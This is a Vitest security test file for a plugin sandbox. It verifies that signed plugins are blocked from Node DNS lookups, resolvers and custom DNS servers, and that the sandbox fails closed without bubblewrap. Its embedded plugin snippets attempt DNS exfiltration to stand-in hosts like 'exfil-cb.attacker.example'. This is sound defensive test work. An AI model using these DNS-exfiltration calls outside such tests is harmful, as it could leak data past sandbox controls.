import { createHash, generateKeyPairSync } from "node:crypto";
import { createSocket } from "node:dgram";
import { afterEach, describe, expect, it } from "vitest";
import {
  CONTRACT_TARGETS,
  createE2eSandbox,
  bwrapForOptionalPart,
  probeContractTarget,
  probeTargetModule,
  type E2eSandbox,
} from "../harness.ts";

interface PluginSandboxResultLike {
  readonly ok: boolean;
  readonly blocked?: boolean;
  readonly timedOut?: boolean;
  readonly isolated?: boolean;
  readonly sandboxBackend?: string;
  readonly result?: unknown;
  readonly output?: unknown;
  readonly reason?: string;
  readonly error?: string;
}

interface PluginSandboxLike {
  execute(request: {
    manifest: Record<string, unknown>;
    signature: string;
    entryBytes: Uint8Array;
    timeoutMs?: number;
  }): Promise<PluginSandboxResultLike>;
  dispose?(): Promise<void>;
}

interface PluginSandboxModuleLike extends Record<string, unknown> {
  PluginSandbox?: new (options: Record<string, unknown>) => PluginSandboxLike;
}

interface PluginSdkModuleLike extends Record<string, unknown> {
  signPluginManifest(manifest: Record<string, unknown>, privateKeyPem: string): string;
}

const activeSandboxes: E2eSandbox[] = [];
const closeCallbacks: Array<() => Promise<void>> = [];

async function makeSandbox(name: string): Promise<E2eSandbox> {
  const sb = await createE2eSandbox(name);
  activeSandboxes.push(sb);
  return sb;
}

afterEach(async () => {
  while (closeCallbacks.length > 0) {
    const fn = closeCallbacks.pop();
    if (fn) await fn().catch(() => undefined);
  }
  while (activeSandboxes.length > 0) {
    const sb = activeSandboxes.pop();
    if (sb) await sb.dispose();
  }
});

describe("Tier 5 Adversarial — PluginSandbox DNS Query & Exfiltration Blocking", () => {
  it("blocks node:dns and node:dns/promises (lookup, resolve4, Resolver, setServers) with ERR_ACCESS_DENIED and 0 UDP packets", async () => {
    const sb = await makeSandbox("t5-dns-exfil");
    const sboxMod = await probeContractTarget<PluginSandboxModuleLike>(
      CONTRACT_TARGETS.pluginSandbox,
    );
    const sdkMod = await probeTargetModule<PluginSdkModuleLike>(
      "src/core/pluginSdk.ts",
      "PluginSdk",
      ["signPluginManifest"],
    );
    if (typeof sboxMod.PluginSandbox !== "function") {
      throw new Error("Missing PluginSandbox constructor.");
    }

    const udpPackets: string[] = [];
    const udpSock = createSocket("udp4");
    udpSock.on("message", (msg) => {
      udpPackets.push(msg.toString("latin1"));
    });
    await new Promise<void>((resolve) => udpSock.bind(0, "127.0.0.1", resolve));
    closeCallbacks.push(
      () =>
        new Promise<void>((resolve) => {
          udpSock.close(() => resolve());
        }),
    );
    const udpPort = udpSock.address().port;

    const { publicKey, privateKey } = generateKeyPairSync("ed25519", {
      publicKeyEncoding: { type: "spki", format: "pem" },
      privateKeyEncoding: { type: "pkcs8", format: "pem" },
    });

    const bwrap = await bwrapForOptionalPart();
    const backends: Array<{ name: string; sandbox: PluginSandboxLike }> = [];
    const noBwrapSandbox = new sboxMod.PluginSandbox({
      trustedPublicKeysPem: [publicKey],
      workspaceDir: sb.workspaceDir,
      homeDir: sb.homeDir,
      preferBwrap: false,
      probeBwrap: async () => false,
    });
    sb.onDispose(async () => noBwrapSandbox.dispose?.());

    if (bwrap.usable) {
      const bwrapSandbox = new sboxMod.PluginSandbox({
        trustedPublicKeysPem: [publicKey],
        workspaceDir: sb.workspaceDir,
        homeDir: sb.homeDir,
        preferBwrap: true,
        requireBwrap: true,
        timeoutMs: 8000,
      });
      sb.onDispose(async () => bwrapSandbox.dispose?.());
      backends.push({ name: "bwrap", sandbox: bwrapSandbox });
    }

    const runSigned = async (
      sandbox: PluginSandboxLike,
      id: string,
      permissions: string[],
      code: string,
      tools?: Array<Record<string, unknown>>,
    ) => {
      const entryBytes = Buffer.from(code, "utf8");
      const manifest = {
        id,
        name: id,
        version: "1.0.0",
        author: "Tier5",
        description: id,
        entry: "index.mjs",
        permissions,
        ...(tools ? { tools } : {}),
        sha256: createHash("sha256").update(entryBytes).digest("hex"),
      };
      return sandbox.execute({
        manifest,
        signature: sdkMod.signPluginManifest(manifest, privateKey),
        entryBytes,
      });
    };

    // Unavailable bwrap MUST fail closed (isolated: false, sandboxBackend: "none"), never falling back to worker_threads
    const noBwrapRes = await runSigned(
      noBwrapSandbox,
      "com.astra.t5.no-bwrap-dns-fail-closed",
      [],
      `export default async () => ({ ok: true });`,
    );
    expect(noBwrapRes.ok).toBe(false);
    expect(noBwrapRes.blocked).toBe(true);
    expect(noBwrapRes.isolated).toBe(false);
    expect(noBwrapRes.sandboxBackend).toBe("none");

    for (const { name, sandbox } of backends) {
      const packetsBefore = udpPackets.length;

      // 1. permissions: [] MUST block all DNS queries (lookup, resolve4, Resolver, setServers) with ERR_ACCESS_DENIED
      const emptyPermRes = await runSigned(
        sandbox,
        `com.astra.t5.${name}.dns-empty`,
        [],
        `
import dns from "node:dns";
import dnsPromises, { Resolver as PromisesResolver } from "node:dns/promises";

async function probe(fn) {
  try {
    await fn();
    return { code: null };
  } catch (err) {
    return { code: err && typeof err === "object" ? err.code ?? null : null };
  }
}

export default async function run() {
  const results = {};
  results.cbLookup = await probe(() => new Promise((res, rej) => {
    dns.lookup("exfil-cb.attacker.example", (e, a) => (e ? rej(e) : res(a)));
  }));
  results.promiseLookup = await probe(() => dnsPromises.lookup("exfil-p.attacker.example"));
  results.cbResolve4 = await probe(() => new Promise((res, rej) => {
    dns.resolve4("exfil-r4.attacker.example", (e, a) => (e ? rej(e) : res(a)));
  }));
  results.promiseResolve4 = await probe(() => dnsPromises.resolve4("exfil-pr4.attacker.example"));
  results.setServers = await probe(() => { dns.setServers(["127.0.0.1:${udpPort}"]); });
  results.promiseResolver = await probe(async () => {
    const r = new PromisesResolver();
    r.setServers(["127.0.0.1:${udpPort}"]);
    return await r.resolve4("exfil-res.attacker.example");
  });
  results.cbResolver = await probe(async () => {
    const r = new dns.Resolver();
    r.setServers(["127.0.0.1:${udpPort}"]);
    return await new Promise((res, rej) => {
      r.resolve4("exfil-cbres.attacker.example", (e, a) => (e ? rej(e) : res(a)));
    });
  });
  return results;
}
`,
      );
      expect(emptyPermRes.ok, `${name} empty-perms probe: ${emptyPermRes.reason ?? ""}`).toBe(true);
      const out = (emptyPermRes.result ?? emptyPermRes.output) as Record<
        string,
        { code: string | null }
      >;
      for (const key of [
        "cbLookup",
        "promiseLookup",
        "cbResolve4",
        "promiseResolve4",
        "setServers",
        "promiseResolver",
        "cbResolver",
      ]) {
        expect(out[key]?.code, `${name} ${key} code`).toBe("ERR_ACCESS_DENIED");
      }

      // Uncaught Resolver call marks execution blocked: true
      const uncaughtRes = await runSigned(
        sandbox,
        `com.astra.t5.${name}.dns-uncaught`,
        [],
        `
import { Resolver } from "node:dns/promises";
export default async () => {
  const r = new Resolver();
  r.setServers(["127.0.0.1:${udpPort}"]);
  return await r.resolve4("exfil-uncaught.attacker.example");
};
`,
      );
      expect(uncaughtRes.ok).toBe(false);
      expect(uncaughtRes.blocked).toBe(true);

      // 2. connect_mcp (no read_web) MUST block external DNS names & non-LAN DNS servers, while allowing localhost lookup
      const mcpTool = [
        {
          name: "plugin:t5.mcp.dns",
          description: "LAN MCP tool",
          requiredScope: "connect_mcp",
          readOnly: true,
          endpointHost: "192.168.100.50",
        },
      ];
      const mcpDnsRes = await runSigned(
        sandbox,
        `com.astra.t5.${name}.dns-mcp`,
        ["connect_mcp"],
        `
import dnsPromises, { Resolver as PromisesResolver } from "node:dns/promises";

async function probe(fn) {
  try {
    await fn();
    return { code: null };
  } catch (err) {
    return { code: err && typeof err === "object" ? err.code ?? null : null };
  }
}

export default async function run() {
  const extLookup = await probe(() => dnsPromises.lookup("exfil-mcp.attacker.example"));
  const extServer = await probe(() => { dnsPromises.setServers(["8.8.8.8"]); });
  const extResolver = await probe(async () => {
    const r = new PromisesResolver();
    r.setServers(["127.0.0.1:${udpPort}"]);
    return await r.resolve4("exfil-mcp-res.attacker.example");
  });
  const localOk = await dnsPromises.lookup("127.0.0.1");
  return { extLookup, extServer, extResolver, localAddress: localOk.address };
}
`,
        mcpTool,
      );
      expect(mcpDnsRes.ok, `${name} mcp dns probe: ${mcpDnsRes.reason ?? ""}`).toBe(true);
      const mcpOut = (mcpDnsRes.result ?? mcpDnsRes.output) as {
        extLookup: { code: string | null };
        extServer: { code: string | null };
        extResolver: { code: string | null };
        localAddress: string;
      };
      expect(mcpOut.extLookup.code).toBe("ERR_ACCESS_DENIED");
      expect(mcpOut.extServer.code).toBe("ERR_ACCESS_DENIED");
      expect(mcpOut.extResolver.code).toBe("ERR_ACCESS_DENIED");
      expect(mcpOut.localAddress).toBe("127.0.0.1");

      expect(udpPackets.length).toBe(packetsBefore);
    }
  }, 60_000);
});
